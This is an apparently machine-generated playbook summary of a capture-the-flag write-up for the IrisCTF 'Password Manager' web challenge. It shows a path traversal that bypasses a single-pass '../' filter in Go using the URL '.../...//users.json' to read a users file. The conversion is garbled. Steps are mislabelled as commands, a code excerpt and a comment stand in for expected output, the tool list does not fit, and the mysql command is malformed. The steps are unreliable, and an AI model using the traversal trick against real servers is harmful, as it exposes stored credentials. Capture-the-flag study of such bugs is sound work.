# Password Manager

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-909017F47F90BD68`
> Repository: kossiitkgp/ctf-writeups
> Original path: irisctf/web/password-manager/README.md
> Source: https://github.com/kossiitkgp/ctf-writeups/blob/6bf2baabd59a04a140692ba724ae05ba08198d00/irisctf/web/password-manager/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Irisctf
**Difficulty:** 

## Description

Public irisctf write-up for Password Manager.

## Concept

Public irisctf write-up for Password Manager.

## Objective

Reproduce the documented solution for Password Manager and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
mysql -u readonly_user -p -h https://password-manager-web.chal.irisc.tf -P
 3306 uwu
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** // You. Shall. Not. Path traverse!

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```go
var PathReplacer = strings.NewReplacer(
	"../", "",
)

path := PathReplacer.Replace(r.URL.Path)
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://password-manager-web.chal.irisc.tf/.../...//users.json

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
<REDACTED_FLAG>
```

## Source

- Repository: `kossiitkgp/ctf-writeups`
- Path: `irisctf/web/password-manager/README.md`
- Commit: `6bf2baabd59a04a140692ba724ae05ba08198d00`
- URL: https://github.com/kossiitkgp/ctf-writeups/blob/6bf2baabd59a04a140692ba724ae05ba08198d00/irisctf/web/password-manager/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
